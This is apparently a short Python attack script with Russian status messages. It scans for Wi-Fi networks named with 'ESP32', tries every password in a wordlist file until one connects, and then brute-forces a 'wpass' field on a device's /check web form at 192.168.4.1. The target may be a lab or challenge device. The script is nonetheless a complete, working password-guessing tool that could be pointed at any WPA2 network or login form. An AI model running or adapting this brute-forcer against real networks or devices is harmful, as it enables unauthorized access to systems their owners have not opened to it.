import pywifi
import time

import requests
from pywifi import const

NETWORK_PATTERN = "ESP32"
TARGET_URL = "192.168.4.1"


def scan_and_select_network():
    wifi = pywifi.PyWiFi()
    iface = wifi.interfaces()[0]
    iface.scan()
    scan_results = iface.scan_results()
    available_networks = list(set([res.ssid for res in scan_results if res.ssid and NETWORK_PATTERN in res.ssid]))
    return available_networks[0] if available_networks else None


def connect_to_network(ssid, password, timeout=0.65):
    wifi = pywifi.PyWiFi()
    iface = wifi.interfaces()[0]
    iface.disconnect()
    profile = pywifi.Profile()
    profile.ssid = ssid
    profile.auth = const.AUTH_ALG_OPEN
    profile.akm.append(const.AKM_TYPE_WPA2PSK)
    profile.cipher = const.CIPHER_TYPE_CCMP
    profile.key = password

    iface.remove_all_network_profiles()
    tmp_profile = iface.add_network_profile(profile)

    iface.connect(tmp_profile)

    start_time = time.time()
    while time.time() - start_time < timeout:
        if iface.status() == const.IFACE_CONNECTED:
            print(time.time() - start_time)
            print(f"\n✅ Успешное подключение к сети '{ssid}'! С паролем {password}")
            return True
        time.sleep(0.1)

    print(f"\n❌ Не удалось подключиться к '{ssid}' - {password}")
    return False


if __name__ == "__main__":
    esp_ssid = None
    while not esp_ssid:
        time.sleep(1)
        esp_ssid = scan_and_select_network()
        if not esp_ssid:
            print("нет доступных сетей")

    with open('PASSWORDS.txt') as file:
        passwords = [i.strip() for i in file.readlines()]
        for password in passwords:
            if connect_to_network(esp_ssid, password):
                time.sleep(1)
                for pswd in passwords:
                    form_data = {
                        "wpass": pswd
                    }
                    try:

                        res = requests.post("http://192.168.4.1/check",data=form_data)
                        print(res.text, res.status_code, pswd)
                        if res.status_code==200:
                            break
                    except Exception as e:
                        print(e)
                break
